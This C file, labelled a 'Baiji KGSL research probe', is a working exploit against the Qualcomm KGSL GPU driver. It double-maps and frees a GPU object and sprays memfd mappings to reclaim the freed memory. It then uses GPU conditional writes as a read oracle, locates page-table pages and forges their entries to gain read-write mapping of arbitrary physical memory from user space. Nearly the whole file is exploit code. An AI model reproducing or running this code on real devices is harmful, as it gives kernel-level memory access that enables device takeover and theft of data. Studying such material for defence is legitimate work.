/*
 * Baiji KGSL research probe.
 * Portions adapted from Gonvar/kgsl-1905-msm8953 (MIT).
 * Upstream portions remain MIT; baiji-specific work is MITNC-1.0.
 * See THIRD_PARTY_NOTICES.md and LICENSES/MIT-kgsl-1905-msm8953.txt.
 * SPDX-License-Identifier: MIT AND LicenseRef-MITNC-1.0
 * Rights-Reserved: TDM reserved under EU 2019/790 Art. 4(3), subject to LICENSE
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

#define KGSL_IOC_TYPE 0x09
#define USE_CPU_MAP 0x10000000ULL
#define ESIZE 0x200000UL
#define RBASE 0x20000000UL
#define RSTRIDE 0x200000UL
#define NREG 1000
#define NPAGES 512
#define MAX_QUERIES 40000

struct kgsl_gpuobj_alloc { uint64_t size, flags, va_len, mmapsize; unsigned int id, metadata_len; uint64_t metadata; };
struct kgsl_gpuobj_free { uint64_t flags, priv; unsigned int id, type, len; };
struct kgsl_gpuobj_info { uint64_t gpuaddr, flags, size, va_len, va_addr; unsigned int id; };
struct kgsl_gpumem_alloc_id { unsigned int id, flags; size_t size, mmapsize; unsigned long gpuaddr; };
struct kgsl_drawctxt_create { unsigned int flags, drawctxt_id; };
struct kgsl_device_waittimestamp_ctxtid { unsigned int context_id, timestamp, timeout; };
struct kgsl_command_object { uint64_t offset, gpuaddr, size; unsigned int flags, id; };
struct kgsl_gpu_command { uint64_t flags, cmdlist; unsigned int cmdsize, numcmds;
  uint64_t objlist; unsigned int objsize, numobjs; uint64_t synclist; unsigned int syncsize, numsyncs, context_id, timestamp; };
#define IOCTL_GPUOBJ_ALLOC _IOWR(KGSL_IOC_TYPE,0x45,struct kgsl_gpuobj_alloc)
#define IOCTL_GPUOBJ_FREE _IOW(KGSL_IOC_TYPE,0x46,struct kgsl_gpuobj_free)
#define IOCTL_GPUOBJ_INFO _IOWR(KGSL_IOC_TYPE,0x47,struct kgsl_gpuobj_info)
#define IOCTL_GPUMEM_ALLOC_ID _IOWR(KGSL_IOC_TYPE,0x34,struct kgsl_gpumem_alloc_id)
#define IOCTL_CTXT_CREATE _IOWR(KGSL_IOC_TYPE,0x13,struct kgsl_drawctxt_create)
#define IOCTL_GPU_COMMAND _IOWR(KGSL_IOC_TYPE,0x4A,struct kgsl_gpu_command)
#define IOCTL_WAITTS _IOW(KGSL_IOC_TYPE,0x7,struct kgsl_device_waittimestamp_ctxtid)
#define KGSL_CONTEXT_PREAMBLE 0x10
#define KGSL_CONTEXT_NO_GMEM_ALLOC 0x2
#define KGSL_CMDBATCH_MEMLIST 0x1
#define KGSL_CMDLIST_IB 0x1
#define T3(op,cnt) ((3u<<30)|(((cnt)-1u)<<16)|(((op)&0xffu)<<8))
#define CP_MEM_WRITE 0x3d
#define CP_COND_WRITE 0x45
#define CP_EVENT_WRITE 0x46
#define CACHE_FLUSH_TS 4

static const int qs[] = {
    0, 1, 2, 3, 16, 32, 48, 64, 80, 96, 100,
    112, 128, 144, 160, 176, 192, 200, 208, 224, 240, 255
};
static const int qn[] = {4, 5, 6, 7, 8, 9, 10, 11, 50, 101, 120, 130};

struct query {
    uint32_t addr, mask, ref;
    uint8_t ne;
};

static int fd;
static unsigned ctx, cmd_id;
static uint32_t *cmd, *mark, *results;
static uint64_t cmd_gpu, mark_gpu, results_gpu;
static unsigned char *thrash_area;

static int submit(uint32_t words) {
    struct kgsl_command_object cob = {0};
    cob.gpuaddr = cmd_gpu;
    cob.size = (uint64_t)words * 4;
    cob.flags = KGSL_CMDLIST_IB;
    struct kgsl_gpu_command gc = {0};
    gc.flags = KGSL_CMDBATCH_MEMLIST;
    gc.context_id = ctx;
    gc.cmdlist = (uint64_t)(uintptr_t)&cob;
    gc.cmdsize = sizeof(cob);
    gc.numcmds = 1;
    int rc = ioctl(fd, IOCTL_GPU_COMMAND, &gc);
    if (rc < 0)
        return rc;
    struct kgsl_device_waittimestamp_ctxtid w = {ctx, gc.timestamp, 3000};
    return ioctl(fd, IOCTL_WAITTS, &w);
}

static uint32_t *emit_mem_write(uint32_t *p, uint32_t addr, uint32_t value) {
    *p++ = T3(CP_MEM_WRITE, 2);
    *p++ = addr;
    *p++ = value;
    return p;
}

static uint32_t *emit_event(uint32_t *p, uint32_t slot, uint32_t value) {
    *p++ = T3(CP_EVENT_WRITE, 3);
    *p++ = CACHE_FLUSH_TS;
    *p++ = (uint32_t)mark_gpu + slot * 4;
    *p++ = value;
    return p;
}

static int oracle_run(const struct query *queries, int count, uint8_t *out);

static void thrash(void) {
    for (size_t i = 0; i < 8 * 1024 * 1024; i += 64)
        thrash_area[i] = (unsigned char)(i >> 6);
}

static int gpu_write32(uint32_t addr, uint32_t value) {
    uint32_t *p = cmd;
    p = emit_mem_write(p, addr, value);
    p = emit_event(p, 0, 0x7000u + (value & 0xfffu));
    return submit((uint32_t)(p - cmd));
}

static uint32_t oracle_read32(uint32_t addr) {
    struct query q[32];
    uint8_t a[32];
    for (int bit = 0; bit < 32; bit++)
        q[bit] = (struct query){addr, 1u << bit, 0, 0};
    if (oracle_run(q, 32, a) < 0)
        return 0xffffffffu;
    uint32_t value = 0;
    for (int bit = 0; bit < 32; bit++)
        if (!a[bit])
            value |= 1u << bit;
    return value;
}

static int oracle_run(const struct query *queries, int count, uint8_t *out) {
    for (int base = 0; base < count; base += 5000) {
        int n = count - base;
        if (n > 5000)
            n = 5000;
        uint32_t *p = cmd;
        for (int i = 0; i < n; i++)
            p = emit_mem_write(p, (uint32_t)results_gpu + (base + i) * 4, 0);
        p = emit_event(p, 0, 0x1000u + (unsigned)base);
        if (submit((uint32_t)(p - cmd)) < 0)
            return -1;
    }
    for (int base = 0; base < count; base += 2000) {
        int n = count - base;
        if (n > 2000)
            n = 2000;
        uint32_t *p = cmd;
        for (int i = 0; i < n; i++) {
            const struct query *q = &queries[base + i];
            *p++ = T3(CP_COND_WRITE, 6);
            *p++ = (q->ne ? 4u : 3u) | 0x110u;
            *p++ = q->addr;
            *p++ = q->ref;
            *p++ = q->mask;
            *p++ = (uint32_t)results_gpu + (base + i) * 4;
            *p++ = 1;
        }
        p = emit_event(p, 1, 0x2000u + (unsigned)base);
        if (submit((uint32_t)(p - cmd)) < 0)
            return -1;
    }
    for (int i = 0; i < count; i++)
        out[i] = results[i] ? 1 : 0;
    return 0;
}

static void *alloc_kernel_map(size_t size, uint64_t *gpu, unsigned *id_out) {
    struct kgsl_gpumem_alloc_id a = {.size = size};
    if (ioctl(fd, IOCTL_GPUMEM_ALLOC_ID, &a) < 0)
        return MAP_FAILED;
    if (gpu)
        *gpu = a.gpuaddr;
    if (id_out)
        *id_out = a.id;
    return mmap(NULL, size, PROT_READ | PROT_WRITE, MAP_SHARED, fd,
                (off_t)a.id << 12);
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    fd = open("/dev/kgsl-3d0", O_RDWR);
    if (fd < 0)
        return 1;
    cmd = alloc_kernel_map(0x10000, &cmd_gpu, &cmd_id);
    mark = alloc_kernel_map(0x1000, &mark_gpu, NULL);
    results = alloc_kernel_map(0x40000, &results_gpu, NULL);
    if (cmd == MAP_FAILED || mark == MAP_FAILED || results == MAP_FAILED) {
        printf("map setup failed: %s\n", strerror(errno));
        return 1;
    }
    memset(mark, 0, 0x1000);
    struct kgsl_drawctxt_create cc = {
        .flags = KGSL_CONTEXT_PREAMBLE | KGSL_CONTEXT_NO_GMEM_ALLOC
    };
    if (ioctl(fd, IOCTL_CTXT_CREATE, &cc) < 0)
        return 1;
    ctx = cc.drawctxt_id;
    thrash_area = mmap(NULL, 8 * 1024 * 1024, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (thrash_area == MAP_FAILED)
        return 1;
    thrash();

    struct kgsl_gpuobj_alloc a = {
        .size = ESIZE, .flags = USE_CPU_MAP, .va_len = ESIZE
    };
    if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &a) < 0) {
        printf("gpuobj alloc: %s\n", strerror(errno));
        return 1;
    }
    size_t maplen = (size_t)a.mmapsize;
    void *first = mmap(NULL, maplen, PROT_READ | PROT_WRITE, MAP_SHARED,
                       fd, (off_t)a.id << 12);
    if (first == MAP_FAILED)
        return 1;
    struct kgsl_gpuobj_info info = {.id = a.id};
    ioctl(fd, IOCTL_GPUOBJ_INFO, &info);
    uint32_t orphan_gpu = (uint32_t)info.gpuaddr;
    void *small = mremap(first, maplen, 0x1000, 0);
    if (small == MAP_FAILED)
        return 1;
    void *second = mmap(NULL, maplen, PROT_READ | PROT_WRITE, MAP_SHARED,
                        fd, (off_t)a.id << 12);
    if (second == MAP_FAILED)
        return 1;
    memset(&info, 0, sizeof(info));
    info.id = a.id;
    ioctl(fd, IOCTL_GPUOBJ_INFO, &info);
    uint32_t tracked_gpu = (uint32_t)info.gpuaddr;
    printf("dual map orphan=%08x tracked=%08x maplen=%zx\n",
           orphan_gpu, tracked_gpu, maplen);

    int backing = memfd_create("kreclaim", 0);
    if (backing < 0 || ftruncate(backing, 0x200000) < 0) {
        printf("memfd: %s\n", strerror(errno));
        return 1;
    }
    void *seed = mmap(NULL, 0x200000, PROT_READ | PROT_WRITE, MAP_SHARED,
                      backing, 0);
    if (seed == MAP_FAILED)
        return 1;
    for (unsigned qi = 0; qi < sizeof(qs) / sizeof(qs[0]); qi++) {
        int q = qs[qi];
        ((uint32_t *)seed)[q * 1024] =
            0xab000000u | ((unsigned)qi << 8) | (unsigned)q;
    }

    void *regions[NREG];
    for (int r = 0; r < NREG; r++) {
        regions[r] = mmap((void *)(RBASE + (unsigned long)r * RSTRIDE),
                          0x200000UL, PROT_READ | PROT_WRITE,
                          MAP_SHARED | MAP_FIXED, backing, 0);
        if (regions[r] == MAP_FAILED) {
            printf("spray mmap r=%d: %s\n", r, strerror(errno));
            return 1;
        }
    }

    cpu_set_t set;
    CPU_ZERO(&set);
    int target_cpu = argc > 1 ? atoi(argv[1]) : 0;
    CPU_SET(target_cpu, &set);
    int pin = sched_setaffinity(0, sizeof(set), &set);
    printf("pin cpu%d rc=%d errno=%d\n", target_cpu, pin, errno);

    struct kgsl_gpuobj_free free_obj = {.id = a.id};
    int fr = ioctl(fd, IOCTL_GPUOBJ_FREE, &free_obj);
    munmap(small, 0x1000);
    munmap(second, maplen);

    for (int r = 0; r < NREG; r++) {
        volatile uint32_t *base = (volatile uint32_t *)regions[r];
        for (unsigned qi = 0; qi < sizeof(qs) / sizeof(qs[0]); qi++) {
            int q = qs[qi];
            base[q * 1024] = base[q * 1024];
        }
    }
    for (int r = 0; r < NREG; r++)
        mprotect(regions[r], 0x200000UL, PROT_READ);
    printf("freed=%d sprayed=%d regions\n", fr, NREG);

    const int np = sizeof(qs) / sizeof(qs[0]);
    const int na = sizeof(qn) / sizeof(qn[0]);
    int stage1_n = NPAGES * (np + na);
    struct query *queries = calloc((size_t)MAX_QUERIES, sizeof(*queries));
    uint8_t *answers = calloc((size_t)MAX_QUERIES, 1);
    if (!queries || !answers || stage1_n > MAX_QUERIES)
        return 1;
    for (int page = 0; page < NPAGES; page++)
        queries[page] = (struct query){
            orphan_gpu + (uint32_t)page * 0x1000u, 0xff000000u, 0xab000000u, 0
        };
    if (oracle_run(queries, NPAGES, answers) < 0) {
        printf("data signature oracle failed\n");
        return 1;
    }
    int data_hits = 0;
    for (int page = 0; page < NPAGES; page++)
        data_hits += answers[page] != 0;
    printf("data signature hits=%d/%d\n", data_hits, NPAGES);

    memset(queries, 0, (size_t)MAX_QUERIES * sizeof(*queries));
    memset(answers, 0, (size_t)MAX_QUERIES);
    int at = 0;
    for (int page = 0; page < NPAGES; page++) {
        uint32_t page_gpu = orphan_gpu + (uint32_t)page * 0x1000u;
        for (int bit = 0; bit < 32; bit++)
            queries[at++] = (struct query){page_gpu, 1u << bit, 0, 0};
    }
    if (oracle_run(queries, at, answers) < 0) {
        printf("word read oracle failed\n");
        return 1;
    }
    int nonzero = 0, pte_low = 0;
    for (int page = 0; page < NPAGES; page++) {
        uint32_t word = 0;
        for (int bit = 0; bit < 32; bit++)
            if (!answers[page * 32 + bit])
                word |= 1u << bit;
        if (word) {
            nonzero++;
            if (nonzero <= 16)
                printf("word page=%d val=%08x\n", page, word);
            if ((word & 3u) == 3u)
                pte_low++;
        }
    }
    printf("word nonzero=%d/%d low2eq3=%d\n", nonzero, NPAGES, pte_low);

    memset(queries, 0, (size_t)MAX_QUERIES * sizeof(*queries));
    memset(answers, 0, (size_t)MAX_QUERIES);
    at = 0;
    for (int page = 0; page < NPAGES; page++) {
        uint32_t page_gpu = orphan_gpu + (uint32_t)page * 0x1000u;
        for (int i = 0; i < np; i++)
            queries[at++] = (struct query){page_gpu + qs[i] * 4u, 3, 3, 0};
        for (int i = 0; i < na; i++)
            queries[at++] = (struct query){page_gpu + qn[i] * 4u, 3, 0, 0};
    }
    if (oracle_run(queries, at, answers) < 0) {
        printf("stage1 oracle failed\n");
        return 1;
    }
    int *candidates = calloc(NPAGES, sizeof(*candidates));
    int ncand = 0;
    for (int page = 0; page < NPAGES; page++) {
        int match = 1;
        int base = page * (np + na);
        for (int i = 0; i < np + na; i++)
            if (!answers[base + i])
                match = 0;
        if (match) {
            candidates[ncand++] = page;
            if (ncand <= 12)
                printf("stage1 page=%d\n", page);
        }
    }
    printf("stage1 candidates=%d/%d\n", ncand, NPAGES);

    int stage2_n = ncand * (np * 2 + na + 1);
    memset(queries, 0, (size_t)MAX_QUERIES * sizeof(*queries));
    memset(answers, 0, (size_t)MAX_QUERIES);
    if (stage2_n > MAX_QUERIES) {
        printf("stage2 too large: %d\n", stage2_n);
        return 1;
    }
    at = 0;
    for (int c = 0; c < ncand; c++) {
        uint32_t page_gpu = orphan_gpu + (uint32_t)candidates[c] * 0x1000u;
        for (int i = 0; i < np; i++) {
            queries[at++] = (struct query){page_gpu + qs[i] * 4u, 0xfff, 0x7df, 0};
            queries[at++] = (struct query){page_gpu + qs[i] * 4u, 0xfff, 0x75f, 0};
        }
        queries[at++] = (struct query){page_gpu, 0xfffff000u, 0, 1};
        for (int i = 0; i < na; i++)
            queries[at++] = (struct query){page_gpu + qn[i] * 4u, 0xffffffffu, 0, 0};
    }
    if (oracle_run(queries, at, answers) < 0) {
        printf("stage2 oracle failed\n");
        return 1;
    }
    int *strong_pages = calloc(NPAGES, sizeof(*strong_pages));
    int strong = 0;
    for (int c = 0; c < ncand; c++) {
        int base = c * (np * 2 + na + 1);
        int ok = 1;
        for (int i = 0; i < np; i++) {
            if (!(answers[base + i * 2] || answers[base + i * 2 + 1])) {
                ok = 0;
                break;
            }
        }
        if (ok && !answers[base + np * 2])
            ok = 0;
        for (int i = 0; ok && i < na; i++)
            if (!answers[base + np * 2 + 1 + i])
                ok = 0;
        if (ok) {
            if (strong < 12)
                printf("strong page=%d\n", candidates[c]);
            strong_pages[strong] = candidates[c];
            strong++;
        }
    }
    printf("stage2 strong=%d/%d\n", strong, ncand);
    int verified_page = -1, owner = -1;
    uint32_t verified_entry0 = 0;
    for (int c = 0; c < strong; c++) {
        int page = strong_pages[c];
        uint32_t page_gpu = orphan_gpu + (uint32_t)page * 0x1000u;
        uint32_t entry0 = oracle_read32(page_gpu);
        if (gpu_write32(page_gpu + 8 * 4, entry0) < 0) {
            printf("forge write failed page=%d\n", page);
            return 1;
        }
        thrash();
        unsigned char vec[16];
        for (int r = 0; r < NREG; r++) {
            memset(vec, 0, sizeof(vec));
            if (mincore(regions[r], 0x9000, vec) == 0 && (vec[8] & 1)) {
                owner = r;
                break;
            }
        }
        gpu_write32(page_gpu + 8 * 4, 0);
        if (owner >= 0) {
            verified_page = page;
            verified_entry0 = entry0;
            printf("verified page=%d e0=%08x owner=%d base=%p\n",
                   page, entry0, owner, regions[owner]);
            break;
        }
        printf("unowned candidate page=%d e0=%08x\n", page, entry0);
    }
    if (owner < 0)
        return 0;

    uint32_t page_gpu = orphan_gpu + (uint32_t)verified_page * 0x1000u;
    uint32_t hw0 = oracle_read32(page_gpu + 0x800u);
    uint32_t entry1 = oracle_read32(page_gpu + 4);
    uint32_t sw_attr_rw = ((verified_entry0 & 0xfffu) & ~0x80u) | 0x40u;
    uint32_t hw_attr_rw = (hw0 & 0xfffu) & ~0x200u;
    printf("attrs sw0=%08x hw0=%08x rw_sw=%03x rw_hw=%03x\n",
           verified_entry0, hw0, sw_attr_rw, hw_attr_rw);
    uint32_t pa0 = verified_entry0 & 0xfffff000u;
    uint32_t pa1 = entry1 & 0xfffff000u;
    uint32_t *probe = (uint32_t *)((unsigned char *)regions[owner] + 8 * 4096);
    gpu_write32(page_gpu + 8 * 4, pa0 | sw_attr_rw);
    gpu_write32(page_gpu + 0x800u + 8 * 4, pa0 | hw_attr_rw);
    thrash();
    uint32_t old = *(volatile uint32_t *)probe;
    uint32_t changed = old ^ 0x55aa55aau;
    *(volatile uint32_t *)probe = changed;
    printf("rw map pa0=%08x old=%08x written=%08x seed0=%08x\n",
           pa0, old, *(volatile uint32_t *)probe, *(uint32_t *)seed);
    *(uint32_t *)seed = old;
    gpu_write32(page_gpu + 8 * 4, pa1 | sw_attr_rw);
    gpu_write32(page_gpu + 0x800u + 8 * 4, pa1 | hw_attr_rw);
    thrash();
    printf("tlb remap pa1=%08x probe=%08x seed1=%08x\n",
           pa1, *(volatile uint32_t *)probe, ((uint32_t *)seed)[1024]);
    gpu_write32(page_gpu + 8 * 4, 0);
    gpu_write32(page_gpu + 0x800u + 8 * 4, 0);
    thrash();
    return 0;
}
